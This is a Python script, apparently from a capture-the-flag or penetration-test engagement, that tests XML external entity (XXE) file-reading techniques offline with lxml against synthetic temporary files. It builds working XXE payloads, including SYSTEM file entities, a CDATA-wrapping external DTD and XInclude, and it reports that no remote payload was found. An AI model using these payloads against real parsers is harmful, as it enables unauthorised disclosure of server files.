#!/usr/bin/env python3
"""Meridian ALT-004: offline-only evaluation of XML source-file reading ideas.

Uses throwaway synthetic files and local lxml. Does not connect to the target,
read an actual application source, or send any HTTP requests.

Run: py meridian_alt04_lxml_offline.py
Requires: py -m pip install lxml
Output: meridian_alt04_offline.json
"""

import argparse
import datetime as dt
import json
from pathlib import Path
import tempfile
from urllib.parse import quote

from lxml import etree


def parse_with_error(xml: bytes, *, network: bool = True):
    parser = etree.XMLParser(load_dtd=True, resolve_entities=True,
                             no_network=not network, recover=False)
    try:
        root = etree.fromstring(xml, parser)
        return {'result': 'parsed', 'text': ''.join(root.itertext())[:1000],
                'errors': [x.message[:180] for x in parser.error_log]}
    except (etree.XMLSyntaxError, ValueError) as exc:
        return {'result': 'rejected', 'exception': str(exc)[:180],
                'errors': [x.message[:180] for x in parser.error_log]}


def run():
    data = []

    def add(test_id, purpose, raw_xml, expect, *, network=False):
        outcome = parse_with_error(raw_xml.encode(), network=network)
        actual = outcome['result']
        passed = actual == expect
        data.append({'test': test_id, 'purpose': purpose,
                     'expected_parse_result': expect,
                     'actual_parse_result': actual, 'as_expected': passed,
                     'errors': outcome.get('errors', []),
                     'local_fixture_text_observed': 'SYNTHETIC' in outcome.get('text', '')})

    with tempfile.TemporaryDirectory(prefix='meridian-alt04-') as tmp:
        root = Path(tmp)
        safe = root / 'basic.txt'
        safe.write_text('SYNTHETIC plain text\n', encoding='utf-8')
        angle = root / 'angle.py'
        angle.write_text('SYNTHETIC if x < y:\n    pass\n', encoding='utf-8')
        unsafe = root / 'unsafe.py'
        unsafe.write_text('SYNTHETIC if x < y and m & mask:\n    pass\n', encoding='utf-8')

        for label, item, expected in (
                ('direct_plain', safe, 'parsed'),
                ('direct_python_angle', angle, 'rejected'),
                ('direct_python_angle_amp', unsafe, 'rejected')):
            add(label, 'Direct external general entity as XML content',
                '<!DOCTYPE a [<!ENTITY file SYSTEM "' + item.as_uri()
                + '">]><a>&file;</a>', expected)

        # An internal-subset DTD cannot reference a parameter entity in a markup declaration.
        internal = (f'<!DOCTYPE a [<!ENTITY % start "<![CDATA[">'
                    f'<!ENTITY % file SYSTEM "{angle.as_uri()}">'
                    '<!ENTITY % end "]]>">'
                    '<!ENTITY combined "%start;%file;%end;">]><a>&combined;</a>')
        add('cdata_internal_subset', 'Attempt to build CDATA in internal subset',
            internal, 'rejected')

        # This *requires* the attacker to control an external DTD, which was NOT
        # established on the target. It shows a local technical precondition.
        external = root / 'external.dtd'
        for label, item, expected in (
                ('cdata_external_angle', angle, 'parsed'),
                ('cdata_external_angle_amp', unsafe, 'rejected')):
            external.write_text(
                '<!ENTITY % begin "<![CDATA[">\n'
                + f'<!ENTITY % target SYSTEM "{item.as_uri()}">\n'
                + '<!ENTITY % finish "]]>">\n'
                + '<!ENTITY % build "<!ENTITY combined \'%begin;%target;%finish;\'>">\n'
                + '%build;\n', encoding='utf-8')
            add(label, 'Controlled external DTD with CDATA wrapping',
                f'<!DOCTYPE a SYSTEM "{external.as_uri()}"><a>&combined;</a>', expected)

        # libxml2 local resolver does not support data: URLs as ad-hoc DTD content.
        literal = quote('<!ENTITY value "SYNTHETIC inline">')
        add('data_url_dtd', 'Can an inline data: URL replace controlled DTD?',
            f'<!DOCTYPE a SYSTEM "data:text/plain,{literal}"><a>&value;</a>',
            'rejected', network=True)

        # XInclude processing is a separate application operation. A plain XML
        # parse leaves xi:include untouched, even though its href points to a file.
        include_xml = ('<a xmlns:xi="http://www.w3.org/2001/XInclude">'
                       + f'<xi:include parse="text" href="{unsafe.as_uri()}"/>'
                       + '</a>')
        p = etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=True)
        x = etree.fromstring(include_xml.encode(), p)
        data.append({'test': 'xinclude_parse_only',
                     'purpose': 'Parse, but do not invoke explicit XInclude expansion',
                     'expected_parse_result': 'unexpanded',
                     'actual_parse_result': 'unexpanded' if not x.text else 'text_present',
                     'as_expected': x.text is None,
                     'local_fixture_text_observed': False})
        etree.ElementTree(x).xinclude()
        data.append({'test': 'xinclude_explicit_api',
                     'purpose': 'Show that *explicitly invoking* xinclude() is required',
                     'expected_parse_result': 'expanded',
                     'actual_parse_result': 'expanded' if 'SYNTHETIC' in ''.join(x.itertext()) else 'not_expanded',
                     'as_expected': 'SYNTHETIC' in ''.join(x.itertext()),
                     'local_fixture_text_observed': 'SYNTHETIC' in ''.join(x.itertext())})

    return {'experiment': 'E-ALT-004',
            'status': 'LOCAL_TEST_ONLY',
            'timestamp_utc': dt.datetime.now(dt.timezone.utc).isoformat(),
            'lxml_version': '.'.join(map(str, etree.LXML_VERSION)),
            'libxml2_version': '.'.join(map(str, etree.LIBXML_VERSION)),
            'target_requests': 0,
            'fixture': 'Temporary synthetic local files only',
            'tests': data,
            'all_tests_as_expected': all(item['as_expected'] for item in data),
            'interpretation': (
                'A controlled external DTD could wrap source with < as CDATA only'
                ' when it does not contain raw &; the internal subset cannot use'
                ' the same PE construction. This does not establish a controllable'
                ' external DTD on Meridian. XInclude requires explicit processing.'
                ' No supported end-to-end remote source-read payload was found.'),
            'flag_found': False}


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument('--output', type=Path, default=Path('meridian_alt04_offline.json'))
    args = p.parse_args()
    result = run()
    args.output.write_text(json.dumps(result, indent=2, ensure_ascii=False) + '\n', encoding='utf-8')
    for test in result['tests']:
        print(('[PASS]' if test['as_expected'] else '[FAIL]'), test['test'],
              '=>', test['actual_parse_result'])
    print('Local only. Output:', args.output)
    return 0 if result['all_tests_as_expected'] else 2


if __name__ == '__main__':
    raise SystemExit(main())
